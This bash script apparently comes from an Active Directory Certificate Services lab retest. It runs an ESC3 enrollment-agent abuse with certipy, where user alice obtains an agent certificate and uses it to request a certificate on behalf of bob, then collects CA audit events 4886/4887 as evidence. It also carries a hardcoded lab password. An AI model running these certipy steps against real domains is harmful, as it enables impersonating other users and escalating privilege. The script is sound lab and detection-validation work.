#!/usr/bin/env bash
# NOTE: this driver ran against the patched-0707-dconly branch, which predates
# item 45, so the old shared password 'P@ssw0rd-user' is correct there.
# The esc-full baseline uses the distinct passwords (see 00-lab-vars.sh).
# r1-item9.sh - item 9: capture 4886/4887 for an ESC3 on-behalf-of issuance
# (alice enrolls an agent cert, then requests bob's certificate with it).
set -uo pipefail
cd "$(dirname "$0")/.."
EV=/opt/adcs-lab/evidence/05-retests/r1
mkdir -p "$EV"
{
  echo "########## item 9 ESC3 $(date -u +%d/%m/%Y\ %H:%M:%S) UTC ##########"
  echo "---------- 1. alice requests the ESC3-Agent certificate ----------"
  ./w3b12/kali.sh 'cd /tmp && rm -f agent.pfx bob-esc3.pfx; certipy req -u alice@lab.local -p "P@ssw0rd-user" -dc-ip 10.0.0.10 -ns 10.0.0.10 -target 10.0.0.11 -ca LAB-CA01-CA -template ESC3-Agent -out agent 2>&1 | tail -8'
  echo "---------- 2. alice uses the agent cert on behalf of LAB\\bob ----------"
  ./w3b12/kali.sh 'cd /tmp && certipy req -u alice@lab.local -p "P@ssw0rd-user" -dc-ip 10.0.0.10 -ns 10.0.0.10 -target 10.0.0.11 -ca LAB-CA01-CA -template User -pfx agent.pfx -on-behalf-of "LAB\\bob" -out bob-esc3 2>&1 | tail -10'
  echo "---------- 3. issued cert subject ----------"
  ./w3b12/kali.sh 'cd /tmp && openssl pkcs12 -in bob-esc3.pfx -nokeys -passin pass: 2>/dev/null | openssl x509 -noout -subject -issuer -serial -text | grep -E "Subject:|Issuer:|Serial|Alternative|UPN" | head -6'
  echo "---------- 4. 4886/4887 ----------"
  ./w3b12/prun.sh ESC-CA01 w3b12/ps/w3b12-40-ca01-4886-4887.ps1 r1-item9-4886 -Tag item9 -Last 4
} 2>&1 | tr -d '\r' | tee "$EV/50-item9-esc3.txt" | tail -45
